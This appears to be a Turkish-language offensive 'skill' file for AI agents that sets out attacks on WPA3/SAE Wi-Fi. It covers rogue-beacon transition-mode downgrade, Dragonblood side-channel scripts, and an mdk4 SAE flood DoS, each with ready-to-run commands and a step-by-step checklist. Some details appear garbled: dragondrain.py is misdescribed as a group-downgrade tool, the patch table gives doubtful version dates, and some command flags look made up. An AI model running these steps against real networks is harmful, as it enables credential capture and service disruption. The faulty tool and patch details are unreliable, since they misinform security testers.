---
name: offensive-wpa3-sae
description: "WPA3 / SAE (Simultaneous Authentication of Equals) saldırı metodolojisi — geçiş modu (karma WPA2/WPA3) seviye düşürme, Dragonblood yan kanal saldırıları (CVE-2019-9494, 9495, 13377, 13456), AP işlemci tüketimi için SAE kimlik doğrulama taşması (auth flooding), Hash-to-Element (H2E) zamanlama analizi, grup seviye düşürme ve 6 GHz / Wi-Fi 6E şartname etkileri (PMF zorunlu, geçiş modu yasak). Hedef WPA3-SAE veya WPA3-Personal/Enterprise yayınladığında ya da şartname gereği WPA3 + PMF zorunlu olan 6 GHz bandında çalışırken kullanılır."
---

# WPA3 / SAE Saldırıları

WPA3, dört yönlü PSK el sıkışmasını SAE (Dragonfly tabanlı parola doğrulamalı anahtar değişimi) ile değiştirerek WPA2'nin çevrimdışı el sıkışma kırma zafiyetini ortadan kaldırır. Basit çevrimdışı kırma mümkün olmasa da, geçiş modu yanlış yapılandırmaları ve ilk SAE uygulamalarındaki yan kanal sızıntıları yeni saldırı yolları sunar.

## Hızlı İş Akışı

1. Hedefin WPA3 yayınladığını doğrulayın (RSN IE içinde AKM SAE = 8)
2. Geçiş modunu (karma WPA2 + WPA3) kontrol edin — en kolay saldırı yoludur
3. Saf WPA3 ise, Dragonblood uygulanabilirliği için AP'nin hostapd sürümünü parmak iziyle belirleyin
4. Ulaşılabilir durumdaysa yan kanal zamanlama veya önbellek saldırılarını değerlendirin
5. Çevrimdışı kırma geçerli değilse, diğer saldırı yüzeylerine (sahte ikiz, PMF kontrolü) geçin

---

## Geçiş Modu Seviye Düşürme (Transition-Mode Downgrade)

Eğer AP hem WPA2-PSK hem de WPA3-SAE destekliyorsa (eski cihazların uyumluluğu için geçiş modu), istemciler WPA2'ye zorlanabilir:

```bash
# İşaretçi (beacon) çerçevelerinde geçiş modunu tespit etme
sudo airodump-ng wlan0mon -c <ch> --bssid <BSSID>
# Şifreleme sütunu WPA2 WPA3 (her ikisini) gösterir
```

Saldırı Adımları:
1. Aynı BSSID/SSID ile **yalnızca RSN-WPA2** duyuran sahte bir işaretçi (beacon) yayınlayın
2. İstemci bu sahte yayına dolaşım (roam) yapar ve WPA2 dört yönlü el sıkışmasını başlatır
3. El sıkışmayı `offensive-wpa2-psk` adımlarındaki gibi yakalayın

```bash
# Yalnızca WPA2-RSN yayını yapmak için airbase-ng kullanımı
airbase-ng -e CorpWiFi -c 6 -W 1 wlan0mon
```

**Neden Çalışır?** AP yalnızca WPA2 duyuruyorsa, WPA3-SAE istemcileri otomatik olarak WPA2-PSK'ya geri döner — geçiş modunda korumalı bir seviye düşürme engeli yoktur. Saf WPA3 (WPA3-only) modunda bu saldırı engellenir.

## Dragonblood (CVE-2019-9494 / 9495 / 13377 / 13456)

Hostapd / wpa_supplicant 2.10 öncesi sürümlerdeki SAE Hunting-and-Pecking algoritmasına yönelik yan kanal ve seviye düşürme zafiyetleridir.

### Önbellek ve Zamanlama Tabanlı Yan Kanal

Orijinal SAE parola-eleman türetimi, parola ve MAC adresine bağlı olarak değişken sayıda döngü çalıştırır. Önbellek isabetleri ve commit aşamasının gözlemlenebilir zamanlaması döngü sayısını dışarıya sızdırır.

```bash
git clone https://github.com/vanhoefm/dragonblood
cd dragonblood

# Zamanlama analizi
python3 dragontime.py --bssid AA:BB:CC:DD:EE:FF --iface wlan0mon --mode timing
```

### Zayıf Gruba Düşürme (Downgrade to Weak Group)

Bazı uygulamalar, istemci talep ederse kullanımdan kaldırılmış MODP grup 5 ile SAE'yi kabul eder. Bu durum çevrimdışı sözlük saldırılarını uygulanabilir kılar:

```bash
python3 dragondrain.py wlan0mon AA:BB:CC:DD:EE:FF
```

### Yama Durumu

| Uygulama | Düzeltilme Tarihi |
|---|---|
| hostapd / wpa_supplicant | Sürüm 2.10 (Nisan 2022) |
| Apple iOS / macOS | 2019 yamaları |
| Windows | 2019–2020 güncellemeleri |
| Gömülü SOHO modemler | Çoğunlukla yamalanmamıştır |

## Hash-to-Element (H2E)

WPA3 R2, döngü sızıntısı olan Hunting-and-Pecking algoritmasını sabit zamanlı çalışan H2E ile değiştirmiştir. Eğer AP RSNXE elemanında H2E duyuruyorsa Dragonblood sınıfı saldırılar uygulanamaz.

## SAE Kimlik Doğrulama Taşması (DoS)

SAE commit aşaması, AP'nin her deneme için yoğun eliptik eğri hesaplaması yapmasını gerektirir. Taşma paketleri, düşük donanımlı AP'lerin işlemcisini tüketerek meşru istemcilerin bağlantısını kesebilir:

```bash
sudo mdk4 wlan0mon a -a AA:BB:CC:DD:EE:FF -m -s 1024
```

*(Yalnızca açık yetkilendirme ile yürütülmelidir).*

## 6 GHz / Wi-Fi 6E Şartname Kuralları

6 GHz bandı (Wi-Fi 6E, 5925–7125 MHz aralığı) şu zorunlulukları getirir:
- **Yalnızca WPA3** (geçiş modu yasaktır)
- **PMF (802.11w) zorunludur** (deauth/disassoc korunur)
- Açık ağlar için **OWE** zorunludur

Bu kurallar nedeniyle, deauth ve geçiş modu seviye düşürme gibi WPA2 dönemi saldırıları 6 GHz üzerinde uygulanamaz.

## Doğrulama Kontrol Listesi

```bash
# 1. Modu belirle
sudo airodump-ng wlan0mon -c <ch> --bssid <BSSID>
# Şifreleme: WPA2 + WPA3 → geçiş modu; Yalnızca WPA3 → saf SAE

# 2. Geçiş modunda seviye düşürmeyi dene
sudo airbase-ng -e <ESSID> -c <ch> -W 1 -z 4 wlan0mon

# 3. İstemcinin WPA2 el sıkışmasını yakala ve offensive-wpa2-psk adımlarına aktar

# 4. Saf WPA3 ise ve 2.10 öncesi hostapd şüphesi varsa Dragonblood betiklerini çalıştır
python3 dragondrain.py wlan0mon <BSSID>
python3 dragontime.py --bssid <BSSID> --iface wlan0mon
```

---

## Temel Referanslar

- Dragonblood: dragonblood.net (Vanhoef + Ronen)
- IEEE 802.11-2020 Şartnamesi
- Kaynak: https://github.com/SnailSploit/offensive-checklist/blob/main/wireless.md
